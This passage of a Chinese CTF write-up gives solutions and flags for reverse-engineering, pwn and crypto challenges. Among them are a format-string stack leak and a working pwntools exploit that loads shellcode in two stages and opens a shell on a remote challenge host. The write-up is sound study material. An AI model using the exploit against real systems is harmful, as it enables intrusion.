117	xor	eax, 17
118	mov	edx, DWORD PTR -4[rbp]
119	movsx	rdx, edx
120	lea	rcx, ng[rip]
121	mov	BYTE PTR [rdx+rcx], al
122	add	DWORD PTR -4[rbp], 1
123.L6:
124	cmp	DWORD PTR -4[rbp], 15
125	jle	.L7
126	mov	rax, QWORD PTR 16[rbp]
127	mov	eax, DWORD PTR [rax]
128	mov	DWORD PTR -8[rbp], eax
129	mov	rax, QWORD PTR 16[rbp]
130	mov	eax, DWORD PTR 4[rax]
131	mov	DWORD PTR -12[rbp], eax
132	mov	DWORD PTR -16[rbp], 0
133	mov	DWORD PTR -24[rbp], -1640531527
134	mov	DWORD PTR -20[rbp], 0
135	jmp	.L8
136.L9:
137	lea	rax, ng[rip]
138	mov	eax, DWORD PTR [rax]
139	mov	DWORD PTR -28[rbp], eax
140	mov	eax, DWORD PTR ng[rip+4]
141	mov	DWORD PTR -32[rbp], eax
142	mov	eax, DWORD PTR ng[rip+8]
143	mov	DWORD PTR -36[rbp], eax
144	mov	eax, DWORD PTR ng[rip+12]
145	mov	DWORD PTR -40[rbp], eax
146	mov	eax, DWORD PTR -24[rbp]
147	add	DWORD PTR -16[rbp], eax
148	mov	eax, DWORD PTR -12[rbp]
149	sal	eax, 4
150	mov	edx, eax
151	mov	eax, DWORD PTR -28[rbp]
152	add	edx, eax
153	mov	ecx, DWORD PTR -12[rbp]
154	mov	eax, DWORD PTR -16[rbp]
155	add	eax, ecx
156	xor	edx, eax
157	mov	eax, DWORD PTR -12[rbp]
158	shr	eax, 5
159	mov	ecx, eax
160	mov	eax, DWORD PTR -32[rbp]
161	add	eax, ecx
162	xor	eax, edx
163	add	DWORD PTR -8[rbp], eax
164	mov	eax, DWORD PTR -8[rbp]
165	sal	eax, 4
166	mov	edx, eax
167	mov	eax, DWORD PTR -36[rbp]
168	add	edx, eax
169	mov	ecx, DWORD PTR -8[rbp]
170	mov	eax, DWORD PTR -16[rbp]
171	add	eax, ecx
172	xor	edx, eax
173	mov	eax, DWORD PTR -8[rbp]
174	shr	eax, 5
175	mov	ecx, eax
176	mov	eax, DWORD PTR -40[rbp]
177	add	eax, ecx
178	xor	eax, edx
179	add	DWORD PTR -12[rbp], eax
180	add	DWORD PTR -20[rbp], 1
181.L8:
182	cmp	DWORD PTR -20[rbp], 31
183	jbe	.L9
184	mov	rax, QWORD PTR 16[rbp]
185	mov	edx, DWORD PTR -8[rbp]
186	mov	DWORD PTR [rax], edx
187	mov	rax, QWORD PTR 16[rbp]
188	add	rax, 4
189	mov	edx, DWORD PTR -12[rbp]
190	mov	DWORD PTR [rax], edx
191	nop
192	add	rsp, 48
193	pop	rbp
194	ret
195	.seh_endproc
196	.section .rdata,"dr"
197.LC0:
198	.ascii "Input your flag: \0"
199.LC1:
200	.ascii "%s\0"
201.LC2:
202	.ascii "flag{\0"
203.LC3:
204	.ascii "Wrong length!\12\0"
205.LC4:
206	.ascii "Wrong flag!\12\0"
207.LC5:
208	.ascii "Right!\12\0"
209.LC6:
210	.ascii "Invalid flag format!\12\0"
211	.text
212	.globl	main
213	.def	main;	.scl	2;	.type	32;	.endef
214	.seh_proc	main
215main:
216.LFB189:
217	push	rbp
218	.seh_pushreg	rbp
219	mov	rbp, rsp
220	.seh_setframe	rbp, 0
221	sub	rsp, 144
222	.seh_stackalloc	144
223	.seh_endprologue
224	call	__main
225	lea	rax, .LC0[rip]
226	mov	rcx, rax
227	call	_Z6printfPKcz
228	lea	rax, -112[rbp]
229	lea	rcx, .LC1[rip]
230	mov	rdx, rax
231	call	_Z5scanfPKcz
232	lea	rdx, .LC2[rip]
233	lea	rax, -112[rbp]
234	mov	r8d, 5
235	mov	rcx, rax
236	call	strncmp
237	test	eax, eax
238	jne	.L11
239	lea	rax, -112[rbp]
240	mov	rcx, rax
241	call	strlen
242	sub	rax, 1
243	movzx	eax, BYTE PTR -112[rbp+rax]
244	cmp	al, 125
245	jne	.L11
246	lea	rax, -112[rbp]
247	mov	rcx, rax
248	call	strlen
249	sub	eax, 6
250	mov	DWORD PTR -12[rbp], eax
251	cmp	DWORD PTR -12[rbp], 32
252	je	.L12
253	lea	rax, .LC3[rip]
254	mov	rcx, rax
255	call	_Z6printfPKcz
256	mov	eax, 0
257	jmp	.L20
258.L12:
259	mov	DWORD PTR -4[rbp], 0
260	jmp	.L14
261.L15:
262	mov	eax, DWORD PTR -4[rbp]
263	sal	eax, 3
264	cdqe
265	lea	rdx, 5[rax]
266	lea	rax, -112[rbp]
267	add	rax, rdx
268	mov	rcx, rax
269	call	_Z2fnPj
270	add	DWORD PTR -4[rbp], 1
271.L14:
272	mov	eax, DWORD PTR -12[rbp]
273	lea	edx, 7[rax]
274	test	eax, eax
275	cmovs	eax, edx
276	sar	eax, 3
277	cmp	DWORD PTR -4[rbp], eax
278	jl	.L15
279	mov	DWORD PTR -8[rbp], 0
280	jmp	.L16
281.L18:
282	mov	eax, DWORD PTR -8[rbp]
283	cdqe
284	sal	rax, 2
285	lea	rdx, 5[rax]
286	lea	rax, -112[rbp]
287	add	rax, rdx
288	mov	ecx, DWORD PTR [rax]
289	mov	eax, DWORD PTR -8[rbp]
290	cdqe
291	lea	rdx, 0[0+rax*4]
292	lea	rax, ezgm[rip]
293	mov	eax, DWORD PTR [rdx+rax]
294	cmp	ecx, eax
295	je	.L17
296	lea	rax, .LC4[rip]
297	mov	rcx, rax
298	call	_Z6printfPKcz
299	mov	eax, 0
300	jmp	.L20
301.L17:
302	add	DWORD PTR -8[rbp], 1
303.L16:
304	mov	eax, DWORD PTR -12[rbp]
305	lea	edx, 3[rax]
306	test	eax, eax
307	cmovs	eax, edx
308	sar	eax, 2
309	cmp	DWORD PTR -8[rbp], eax
310	jl	.L18
311	lea	rax, .LC5[rip]
312	mov	rcx, rax
313	call	_Z6printfPKcz
314	jmp	.L19
315.L11:
316	lea	rax, .LC6[rip]
317	mov	rcx, rax
318	call	_Z6printfPKcz
319.L19:
320	mov	eax, 0
321.L20:
322	add	rsp, 144
323	pop	rbp
324	ret
325	.seh_endproc
326	.def	__main;	.scl	2;	.type	32;	.endef
327	.ident	"GCC: (x86_64-posix-seh-rev0, Built by MinGW-Builds project) 15.1.0"
328	.def	__mingw_vfscanf;	.scl	2;	.type	32;	.endef
329	.def	__mingw_vfprintf;	.scl	2;	.type	32;	.endef
330	.def	strncmp;	.scl	2;	.type	32;	.endef
331	.def	strlen;	.scl	2;	.type	32;	.endef
```

#### Solution

**1. 核心逻辑**

- **输入验证：** 程序要求输入 `flag{...}` 格式的字符串，其中 `{}` 内的内容必须为 32 字节。
- **分块加密：** 程序将 `{}` 内的 32 字节数据分为 4 个 8 字节的块。
- **加密函数：** 对每个块调用加密函数 `_Z2fnPj`，是标准的 TEA 加密算法
- **结果比对：** 将 4 个块加密后的 32 字节结果与全局数据 `ezgm` 进行比对

**2. TEA 算法参数**

- **密文 (Ciphertext)**: 存储在 `ezgm` 数组中
- **密钥 (Key)**: 密钥派生自全局变量 `ng` (`sp\x7fvuctp|xeb|hv~`)

**3. 交替密钥**

加密函数 `_Z2fnPj` 在每次被调用时都会执行以下操作：

1. 读取全局变量 `ng` 的当前值
2. 将其逐字节与 `17` (0x11) 进行异或
3. **将异或结果写回 `ng`**，覆盖其原始内容
4. 使用这个新生成的值作为 TEA 密钥

由于 `main` 函数连续调用 `_Z2fnPj` 四次，导致 `ng` 的状态在两个值之间来回切换：

- **第 1、3 次调用 (处理块 0, 2)**:
  - 密钥为 `sp\x7fvuctp|xeb|hv~` `XOR 17` = `bangdreamitsmygo`
- **第 2、4 次调用 (处理块 1, 3)**:
  - 密钥为 `bangdreamitsmygo` `XOR 17` = `sp\x7fvuctp|xeb|hv~`

python

```python
1import struct
2
3def decrypt(v, k):
4    """TEA Decryption"""
5    v0, v1 = v
6    delta = 0x9E3779B9
7    k0, k1, k2, k3 = k
8    sum_val = (delta * 32) & 0xFFFFFFFF
9    for _ in range(32):
10        v1 = (v1 - ((((v0 << 4) + k2) & 0xFFFFFFFF) ^ ((v0 + sum_val) & 0xFFFFFFFF) ^ (((v0 >> 5) + k3) & 0xFFFFFFFF))) & 0xFFFFFFFF
11        v0 = (v0 - ((((v1 << 4) + k0) & 0xFFFFFFFF) ^ ((v1 + sum_val) & 0xFFFFFFFF) ^ (((v1 >> 5) + k1) & 0xFFFFFFFF))) & 0xFFFFFFFF
12        sum_val = (sum_val - delta) & 0xFFFFFFFF
13    return [v0, v1]
14
15# 密文
16ezgm_signed = [
17    1210405119, 710975774, -90350153, -1958008304,
18    -745722482, 67707510, -86515270, -1728462407
19]
20ezgm_unsigned = list(struct.unpack('<8I', struct.pack('<8i', *ezgm_signed)))
21
22# 交替使用的两个密钥
23key1_bytes = b'bangdreamitsmygo'
24key2_bytes = b'sp\x7fvuctp|xeb|hv~'
25key1 = list(struct.unpack('<4I', key1_bytes))
26key2 = list(struct.unpack('<4I', key2_bytes))
27keys = [key1, key2]
28
29# 分块解密
30decrypted_bytes = b""
31for i in range(4):
32    current_key = keys[i % 2]
33    block_index = i * 2
34    block = ezgm_unsigned[block_index : block_index + 2]
35    decrypted_block = decrypt(block, current_key)
36    decrypted_bytes += struct.pack('<2I', *decrypted_block)
37
38# 输出 Flag
39flag_content = decrypted_bytes.decode('ascii')
40print(f"flag{{{flag_content}}}")
```

#### FLAG

flag

```
🚩flag{4553m81y_5_s0o0o0_345y_jD5yQ5mD9}
```

### Look at me carefully

#### Challenge

> 真的需要仔细看吗？
>
> 【难度：中等】

#### Solution

1. 输入长度验证

程序首先检查用户输入的字符串长度是否为 36：

c

```c
1if ( &v8[strlen(v8) + 1] - &v8[1] == 36 )
```

2. 目标字符串与处理流程

程序定义了一个硬编码的目标字符串：

c

```c
1strcpy(cH4_1elo_ookte?0dv__alafle___5yygume, "cH4_1elo{ookte?0dv_}alafle___5yygume");
```

该字符串长度为 36，是验证时的期望结果。

随后，程序调用 `sub_4016E0` 函数 38 次，每次传入用户输入 `v8` 和一个固定的索引（如 27、5、6、9……）。虽然调用次数为 38，但最终仅前 36 字节参与比较

因此我们只需关注前 36 次有效调用中对应输入索引 < 36 的部分，提取这些索引得到处理顺序列表：

python

```python
1order = [
2    27, 5, 6, 9, 28, 18, 32, 29, 4, 11,
3    15, 17, 22, 8, 34, 16, 19, 7, 26, 35,
4    2, 14, 21, 0, 1, 25, 13, 23, 20, 30,
5    33, 10, 3, 12, 24, 31
6]
```

3. 函数行为分析

`sub_4016E0` 的作用是将 `v8[a3]`（即 flag 的第 `a3` 个字符）经过一系列运算后，写入 `v6` 的下一个空位置（由当前 `v6` 长度 `v5` 决定）

尽管函数内部包含复杂的混淆逻辑，但关键观察如下：

- 每次调用 `sub_4016E0` 时，`v6` 的当前长度 `v5` 等于调用次数（从 0 开始）
- 因此第 `i` 次调用（`i` 从 0 到 35）将结果写入 `v6[i]`
- 所有混淆操作（包括 `sub_401300` 对内存的修改）在整体流程中 **不改变输入字符与输出字节之间的一一对应关系**，因为：
  - 混淆仅作用于 `v6` 和 `v8` 的前几个字节
  - 但 `sub_4016E0` 每次处理的是 **不同位置的输入字符**
  - 最终 `v6` 的每个字节仅由 **对应索引的输入字符唯一决定**

若假设 `sub_4016E0` 的净效果是恒等映射（即 `v6[i] = v8[order[i]]`），则重建的 flag 具有合法格式和语义，说明该假设成立。即使存在异或等简单变换，由于目标字符串已知，且变换可逆，最终仍能通过排列还原。

4. 逆向重建 flag

设目标字符串为：

text

```
1T = "cH4_1elo{ookte?0dv_}alafle___5yygume"
```

根据处理顺序 `order`，有：

text

```
1v6[0]  = f(order[0])  = f(27)  → 应等于 T[0] = 'c'
2v6[1]  = f(order[1])  = f(5)   → 应等于 T[1] = 'H'
3...
4v6[35] = f(order[35]) = f(31)  → 应等于 T[35] = 'e'
```

因此 flag 的第 `order[i]` 个字符等于 `T[i]`。

据此，初始化一个长度为 36 的字符数组 `flag`，遍历 `i = 0` 到 `35`：

python

```python
1flag[order[i]] = T[i]
```

逐位填充后得到：

text

```
1索引:  0  1  2  3  4  5  6  7  8  9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35
2字符:  f  l  a  g  {  H  4  v  e  _  y  o  u  _  l  o  0  k  e  d  _  a  t  _  m  e  _  c  1  o  5  e  l  y  ?  }
```

拼接后得到完整 flag：

flag

```
🚩flag{H4ve_you_lo0ked_at_me_c1o5ely?}
```

#### FLAG

flag

```
🚩flag{H4ve_you_lo0ked_at_me_c1o5ely?}
```

### 采一朵花，送给艾达（1）

#### Challenge

> 哎呀我手动分析得了MVP
>
> IDA反汇编不出来，躺赢狗
>
> 【难度：中等】

#### Solution

**1. 关键逻辑定位**

- 通过函数与字符串交叉观察，确定核心逻辑在 `main`，涉及：

  - 输入读取到缓冲 `Str`，随后长度校验为 0x28（40）
  - 密钥字符串：“EasyJunkCodes”
  - 初始化 RC4 状态 `rc4_init`，对拷贝后的输入缓冲 `var_430` 调用 `rc4_crypt`
  - 将处理结果逐字节与期望数组 `var_560` 比较，相等输出成功提示
- `main` 汇编关键路径（省略与流程无关的干扰指令）：

  1. `scanf("%s", Str)` 读取输入
  2. `strlen(Str)` -> `var_14`，并比较 `var_14 == 0x28`
  3. 准备密钥指针到 `"EasyJunkCodes"`，调用 `rc4_init(&var_530, key, key_len)`
  4. 将输入拷贝到工作缓冲 `var_430`，然后 `rc4_crypt(&var_530, var_430, var_14)`
  5. 循环比较：`var_430[i]` 与 `var_560[i]`（共40字节）

**2. 期望数组 var_560 的构造来源**

- `var_560` 由 5 个 QWORD 立即数按小端写入组成（总计40字节）。在 `main` 的常量写入序列中可见如下立即数：

  - 前16字节（两个 QWORD）：
    - qword0 = 0x1175640343C17FC7
    - qword1 = 0xDF23C0F6558CB888
  - 后24字节（三个 QWORD）：
    - 0xF2F082F69E2E0F4D
    - 0xE1278329086B51BC
    - 0x4E4F80B188C6BDCB
- 小端拼接说明：每个 QWORD 按低字节先的顺序展开为 8 个字节，依次连接为期望数组的 40 个元素

**3. RC4 变体语义重建**

- rc4_init（两阶段）：

  1. 填充状态 S：`S[i] = (-i) & 0xFF`，i 从 0..255
  2. KSA-like 置换（结合密钥）：
     - `j = (S[i] + j + key[i % key_len]) & 0xFF`
     - 交换：`swap(S[i], S[j])`
- rc4_crypt（PRGA变体与输出规则）：

  1. 每字节步进：
     - `i = (i + 1) & 0xFF`
     - `j = (j + S[i]) & 0xFF`
     - `swap(S[i], S[j])`
     - `t = (S[i] + S[j]) & 0xFF`
     - `k = S[t]`（当次密钥流字节）
  2. 输出规则（与输入相加）：`cipher[i] = plain[i] + k`（字节加法 mod 256）
     - 因而解密为：`plain[i] = (expected[i] - k) & 0xFF`

**4. 解密方法步骤**

- 密钥固定为 `"EasyJunkCodes"`；key_len 为该字符串长度
- 按 3. 的 rc4_init 与 rc4_crypt 语义生成 40 字节密钥流 `keystream[0..39]`
- 构造 `expected[0..39]`：
  - 先将 qword0、qword1 展开并拼为前 16 字节
  - 再将后三个 QWORD 展开并拼为后 24 字节
- 逐字节计算明文：
  - `flag[i] = (expected[i] - keystream[i]) & 0xFF`，i = 0..39
- 将所得字节按 ASCII 解码，即为最终输入字符串

python

```python
1import argparse
2
3key = b"EasyJunkCodes"
4key_len = len(key)
5
6def rc4_setup_and_keystream(nbytes=40):
7    S = [0] * 256
8    for i in range(256):
9        S[i] = (-i) & 0xFF
10    j = 0
11    for i in range(256):
12        a = S[i]
13        b = key[i % key_len]
14        j = (a + j + b) & 0xFF
15        S[i], S[j] = S[j], S[i]
16    keystream = []
17    i = 0
18    j = 0
19    for _ in range(nbytes):
20        i = (i + 1) & 0xFF
21        j = (j + S[i]) & 0xFF
22        S[i], S[j] = S[j], S[i]
23        t = (S[i] + S[j]) & 0xFF
24        k = S[t]
25        keystream.append(k)
26    return keystream
27
28def qword_le_bytes(x):
29    return [(x >> (8*k)) & 0xFF for k in range(8)]
30
31def recover_flag(q0, q1):
32    # 期望数组的五个 QWORD（小端展开）
33    expected = (
34        qword_le_bytes(q0) +
35        qword_le_bytes(q1) +
36        qword_le_bytes(0xF2F082F69E2E0F4D) +
37        qword_le_bytes(0xE1278329086B51BC) +
38        qword_le_bytes(0x4E4F80B188C6BDCB)
39    )
40    ks = rc4_setup_and_keystream(40)
41    plain = [(expected[i] - ks[i]) & 0xFF for i in range(40)]
42    return bytes(plain)
43
44if __name__ == "__main__":
45    parser = argparse.ArgumentParser()
46    parser.add_argument("--qword0", required=False, default="0x1175640343C17FC7")
47    parser.add_argument("--qword1", required=False, default="0xDF23C0F6558CB888")
48    args = parser.parse_args()
49    q0 = int(args.qword0, 16)
50    q1 = int(args.qword1, 16)
51    flag_bytes = recover_flag(q0, q1)
52    print(flag_bytes.decode("ascii", errors="replace"))
```

#### FLAG

flag

```
🚩flag{Junk_C0d3s_4Re_345y_t0_rEc0gn1Ze!!}
```

## Pwn

### 刻在栈里的秘密

#### Challenge

> 欢迎来到 x64 位餐厅！服务员 printf 先生有点健忘，他只能记住您菜单上的前 6 道菜 (RDI, RSI, RDX…)，再多就只能堆在摇摇晃晃的餐盘 (栈) 上了。更糟糕的是，他会把你写的菜单原封不动地大声念出来。你能设计一份别有用心的菜单，让他念着念着，就把秘密房间的密码念给你听吗？
>
> 【难度：简单】

#### Solution

text

```
1现在有一个密码隐藏在栈上(•̀ᴗ• )
2你需要做的是通过格式化字符串来泄露这个密码o(´^｀)o！m, 告诉我密码我就给你flag
3哦，对了对了，你还要告诉我指向这个密码的地址
4在此之前, 你可以了解一下各个格式化字符串的用法, 例如 %p, %s, %d, 以及 $ 符号. emmm...还有 x86-64 函数调用约定!
5
6指向密码的指针被存放在了 0x7fffb3af6fc0 中, 同时栈顶指针是 0x7fffb3af6f40 .
7他们之间的距离是:也就是说, 在printf之前, 格式字符串的参数看起来就像 ( *・ω・)
8
90x7fffb3af6fc0: [?] <-- 密码在这里捏
100x7fffb3af6fb8: [?]
110x7fffb3af6fb0: [?]
120x7fffb3af6fa8: [?]
130x7fffb3af6fa0: [?]
140x7fffb3af6f98: [?]
150x7fffb3af6f90: [?]
160x7fffb3af6f88: [?]
170x7fffb3af6f80: [?]
180x7fffb3af6f78: [?]
190x7fffb3af6f70: [?]
200x7fffb3af6f68: [?]
210x7fffb3af6f60: [?]
220x7fffb3af6f58: [?]
230x7fffb3af6f50: [?]
240x7fffb3af6f48: [?]
250x7fffb3af6f40: [?]
260x7fffb3af6f38: [?]
270x7fffb3af6f30: [?] <-- 栈顶在这里捏
28R9:             [?]
29R8:             [?]
30RCX:            [?]
31RDX:            [?]
32RSI:            [?]
33RDI:            [格式化字符串]
34
35现在给你两次输入的机会, 补要输入太长的数据哦.
36接着我会使用printf, 用你的输入作为printf的参数.
37看起来就像 printf(your_input), 实际上这样是很危险的, 好孩子不要模仿^^. 来吧让我看看你的输入
38|20:%20$p|21:%21$p|22:%22$p|23:%23$p|24:%24$p|25:%25$p|26:%26$p|
39printf第 1 次启动!
40|20:(nil)|21:(nil)|22:(nil)|23:(nil)|24:0x7fffb3af6f70|25:(nil)|26:(nil)|
41
42再来一次 !
43%24$p,%24$s
44printf第 2 次启动!
450x7fffb3af6f70,KMXXCLGEZSDOFVE
46
47现在来验证一下密码吧 ( ⁼̴̀ .̫ ⁼̴ )✧！输入你的密码：
48KMXXCLGEZSDOFVE
49现在来验证一下密码的指针吧 ( ⁼̴̀ .̫ ⁼̴ )✧！输入你的密码：
50给我输入一个类似 0x114514 的 16 进制数!
510x7fffb3af6f70
52好棒 ̋(๑˃́ꇴ˂̀๑) 给你flag
53flag{149eefbb-de23-4754-9333-76cb12ff0bb7}
```

#### FLAG

flag

```
🚩flag{149eefbb-de23-4754-9333-76cb12ff0bb7}
```

### input_small_function

#### Challenge

> 密码的为什么能输入的字符这么少
>
> 【难度：中等】

#### Solution

先分析主函数：

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  void *buf;
4
5  init(argc, argv, envp);
6  // 1. 在固定地址 0x114514 映射一块可读、可写、可执行(RWX)的内存
7  buf = mmap((void *)0x114514, 0x1000u, 7, 34, -1, 0);
8  puts("please input a small function (also after compile)");
9  // 2. 从标准输入读取最多 0x14 (20) 字节到这块内存
10  read(0, buf, 0x14u);
11  clear();
12  // 3. 将这块内存当作函数指针直接调用执行
13  ((void (*)(void))buf)();
14  return 0;
15}
```

1. **mmap**：程序在固定的、已知的地址 `0x114514` 申请了一页内存。关键在于权限 `prot=7`，即 `PROT_READ | PROT_WRITE | PROT_EXEC`，这是一块可读可写可执行（RWX）的内存区域。
2. **read**：程序向这块内存中读取用户输入，但长度被严格限制在 `0x14`，即20个字节。
3. **call**：程序直接将用户输入的内容当作机器码来执行。

漏洞点在于我们可以直接向一块可执行内存写入并执行任意代码，挑战在于只有 20字节 的空间，而一个标准的 64 位 shellcode 通常需要超过20字节。

为了绕过20字节的限制可以采用分阶段加载的策略：

1. **第一阶段**：先发送一段极小的 “加载器” shellcode（stager），它必须小于等于20字节。这个 stager 的功能是再次调用 `read` 系统调用，从标准输入读取一段更长的 shellcode 到 `0x114514` 这个地址。
2. **第二阶段**：当 stager 执行并阻塞在 `read` 时再发送用于获取 shell 的完整 shellcode。
3. **控制流转移**：当第二次 `read` 完成后，第二阶段的 shellcode 会覆盖掉第一阶段的 stager，因此，stager 必须在最后包含一条指令，将程序执行流（RIP）重新导向 `0x114514` 的开头，以确保发送的第二阶段 shellcode 能从头开始被完整执行。

**1. 第一阶段：**

stager 需要完成两件事：

1. 执行 `read(0, 0x114514, 0x50)`
2. 跳转回 `0x114514`

为了将代码压缩到20字节内，构造如下汇编指令：

asm

```asm
1; 调用 read(0, 0x114514, 0x50) - 13 bytes
2; 使用 32 位寄存器指令可以节省字节
3xor eax, eax          ; syscall read = 0 (2 bytes)
4xor edi, edi          ; fd stdin = 0 (2 bytes)
5mov esi, 0x114514     ; buffer address (5 bytes)
6mov dl, 0x50          ; size to read (2 bytes)
7syscall               ; 发起系统调用 (2 bytes)
8
9; 跳转回缓冲区开头 - 7 bytes
10mov eax, 0x114514     ; 将绝对地址加载到寄存器 (5 bytes)
11jmp rax               ; 通过寄存器间接跳转 (2 bytes)
```

这段 shellcode 的总长度为 `13 + 7 = 20` 字节，正好满足题目 `0x14` 字节的限制。

**2. 第二阶段：**

使用 `pwntools` 的 `shellcraft` 模块来生成 shellcode：

python

```python
1stage2_shellcode = asm(shellcraft.sh())
```

exp 如下：

python

```python
1# -*- coding: utf-8 -*-
2from pwn import *
3
4# 设置目标架构和操作系统
5context.arch = 'amd64'
6context.os = 'linux'
7context.log_level = 'info'
8
9HOST = '8.147.134.121'
10PORT = 26655
11BUF_ADDR = 0x114514
12
13p = remote(HOST, PORT)
14
15# --- Stage 1 ---
16# 1. 调用 read(0, BUF_ADDR, 0x50) 再次读取
17# 2. 读取完成后，跳转回 BUF_ADDR 的开头，以执行 Stage 2 shellcode
18stage1_asm = f"""
19    /* Part 1: Call read(0, BUF_ADDR, 0x50) */
20    xor eax, eax          /* syscall read = 0 */
21    xor edi, edi          /* fd stdin = 0 */
22    mov esi, {BUF_ADDR}   /* buffer address */
23    mov dl, 0x50          /* size to read */
24    syscall               /* Make the call */
25
26    /* Part 2: Jump back to the start of the buffer */
27    mov eax, {BUF_ADDR}   /* Load the absolute address into eax */
28    jmp rax               /* Jump to it */
29"""
30stage1_shellcode = asm(stage1_asm)
31
32# 检查 stager 长度
33log.info(f"Stage 1 (stager) shellcode: {stage1_shellcode.hex()}")
34log.info(f"Stage 1 (stager) shellcode length: {len(stage1_shellcode)} bytes")
35
36# 断言确保长度正确
37assert len(stage1_shellcode) <= 0x14, "Stage 1 shellcode is too long!"
38# 填充到20字节
39stage1_shellcode = stage1_shellcode.ljust(0x14, b'\x90') # Pad with NOPs
40
41# --- Stage 2 ---
42# 获取 shell
43stage2_shellcode = asm(shellcraft.sh())
44log.info(f"Stage 2 (main) shellcode length: {len(stage2_shellcode)} bytes")
45
46
47p.recvuntil(b"please input a small function (also after compile)\n")
48
49log.info("Sending Stage 1 (stager with jump) shellcode...")
50p.send(stage1_shellcode)
51
52sleep(0.2)
53
54log.info("Sending Stage 2 (main) shellcode...")
55p.send(stage2_shellcode)
56
57p.interactive()
```

#### FLAG

flag

```
🚩flag{69e91513-a99d-403b-8f3f-0afd9ec5b32e}
```

## Crypto

### 置换

#### Challenge

> 我一看数学就头疼怎么办？(把解密出的文本用flag{}裹上提交)
>
> 【难度：中等】

> Hello, guys!
> Let’s learn something new today.[1](#user-content-fn-1)
>
> ---
>
> 在一个集合（例如 ）中，**置换**是一个把集合元素重新排列的函数。
>
> 例如：
>
> 我们可以可视化为：
>
> 或者使用 **轮换表示法（cycle notation）**：
>
> 如果想组合两个置换  和 ，写作：
>
> **例子：**
>
> ---
>
> 把字母映射到数字：
>
> 我们定义一个置换 ，它是 **两个简单  置换的复合**：
>
> 加密操作：
>
> **例子:**
>
>
>
> ---
>
> 你的密文：
>
> `SUFK_D_SJNPHA_PARNUTDTJOI_WJHH_GACJIJTAHY_IOT_STUNP_YOU.`

#### Solution

1. 加密是函数 F 的应用：

   其中
2. 解密是应用 F 的逆函数：
3. 对于复合函数，逆的顺序是相反的：

   这意味着解密时，我们需要**先应用  的逆，再应用  的逆**
4. 只需将轮换中的元素顺序颠倒即可求得一个轮换的逆：例如轮换  的作用是 ，它的逆操作就是 ，也就是轮换  或
5. **计算  和** ：

编写Python脚本解题：

1. 定义一个函数，将轮换表示法（字符串）转换为一个字典，方便查找映射关系。
2. 创建  和  的映射字典。
3. 遍历密文，对每个字母执行解密操作：`字母 -> 数字 -> 应用 σ₂⁻¹ -> 应用 σ₁⁻¹ -> 数字 -> 字母`。
4. 非字母字符（如 `_` 和 `.`）保持不变。

python

```python
1import re
2
3def parse_cycles_to_map(cycle_notation_str: str) -> dict[int, int]:
4    """
5    将轮换表示法字符串解析为Python字典
6    """
7    permutation_map = {}
8    # 使用正则表达式找到所有括号内的内容
9    cycles = re.findall(r'\((.*?)\)', cycle_notation_str)
10
11    for cycle in cycles:
12        # 将字符串 "1 2 3" 转换成整数列表 [1, 2, 3]
13        numbers = [int(n) for n in cycle.split()]
14
15        if len(numbers) < 2:
16            continue
17
18        # 创建映射关系：n1 -> n2, n2 -> n3, ..., nk -> n1
19        for i in range(len(numbers) - 1):
20            permutation_map[numbers[i]] = numbers[i+1]
21        # 最后一个数字映射回第一个
22        permutation_map[numbers[-1]] = numbers[0]
23
24    return permutation_map
25
26# 0. 密文
27ciphertext = "SUFK_D_SJNPHA_PARNUTDTJOI_WJHH_GACJIJTAHY_IOT_STUNP_YOU."
28
29# 1. 定义两个置换的逆
30# 原置换:
31# s1 = "(1 3 5 7)(2 4 6)(8 10 12 14)"
32# s2 = "(1 2 3 4 5 6 7)(8 9 10 11 12 13 14)"
33
34# 逆置换 (颠倒每个轮换内部的顺序)
35s1_inv_str = "(7 5 3 1)(6 4 2)(14 12 10 8)"
36s2_inv_str = "(7 6 5 4 3 2 1)(14 13 12 11 10 9 8)"
37
38# 2. 将逆置换转换为映射字典
39s1_inv_map = parse_cycles_to_map(s1_inv_str)
40s2_inv_map = parse_cycles_to_map(s2_inv_str)
41
42# 3. 遍历密文进行解密
43plaintext = []
44for char in ciphertext:
45    if 'A' <= char <= 'Z':
46        # 字母 -> 数字 (A=1, B=2, ...)
47        num = ord(char) - ord('A') + 1
48
49        # 解密 F_inv = s1_inv o s2_inv
50        # 首先应用 s2_inv
51        # .get(num, num) 表示如果num不在映射中，则它映射到自身
52        num_after_s2_inv = s2_inv_map.get(num, num)
53
54        # 然后应用 s1_inv
55        decrypted_num = s1_inv_map.get(num_after_s2_inv, num_after_s2_inv)
56
57        # 数字 -> 字母
58        decrypted_char = chr(decrypted_num - 1 + ord('A'))
59        plaintext.append(decrypted_char)
60    else:
61        # 非字母字符保持原样
62        plaintext.append(char)
63
64# 4. 组合并打印结果
65flag = "".join(plaintext)
66print("flag{"+flag+"}")
```

#### FLAG

flag

```
🚩flag{SUCH_A_SIMPLE_PERMUTATION_WILL_DEFINITELY_NOT_STUMP_YOU.}
```

### FHE: 0 and 1

#### Challenge

> 千里之堤，溃于蚁穴
>
> 【难度：简单】

python

```python
1import uuid
2import random
3from Crypto.Util.number import getPrime
4
5flag = "flag{" + str(uuid.uuid4()) + "}"  # 生成随机 flag
6binary_flag = ""  # 存储 flag 对应的二进制字符串
7
8# 将每个字符转换为 8 位二进制
9for ch in flag:
10    # ord(ch) 得到字符的 ASCII 值
11    # bin(...) 得到二进制字符串，去掉 '0b' 前缀并补齐 8 位
12    binary_flag += bin(ord(ch))[2:].zfill(8)
13
14p = getPrime(128)   # 生成大素数 p
15
16# -------------------------------
17# 加密逻辑
18# -------------------------------
19ciphertext = []  # 存储加密后的每一位
20public_keys = []  # 存储每一位对应的 public key
21
22for bit in binary_flag:
23    # 随机生成一个大整数作为公钥
24    rand_multiplier = random.randint(p // 4, p // 2)
25    rand_offset = random.randint(1, 10)
26    pk_i = p * rand_multiplier + rand_offset
27    public_keys.append(pk_i)
28
29    # 加密：bit + 一个小随机数 + p 的倍数
30    small_noise = 2 * random.randint(1, p // 2**64)
31    large_noise = p * random.randint(p // 4, p // 2)
32    c_i = int(bit) + small_noise + large_noise
33    ciphertext.append(c_i)
34
35# -------------------------------
36# 保存公钥和密文到文件
37# -------------------------------
38with open("pk.txt", "w") as f:
39    f.write(str(public_keys))
40
41with open("c.txt", "w") as f:
42    f.write(str(ciphertext))
```

#### Solution

**加密逻辑分析**

1. **密钥 `p`**：脚本的核心秘密是一个128位的素数 `p`，这个 `p` 在整个加密过程中保持不变，但没有被保存到任何文件中。因此解密的第一步就是恢复 `p`
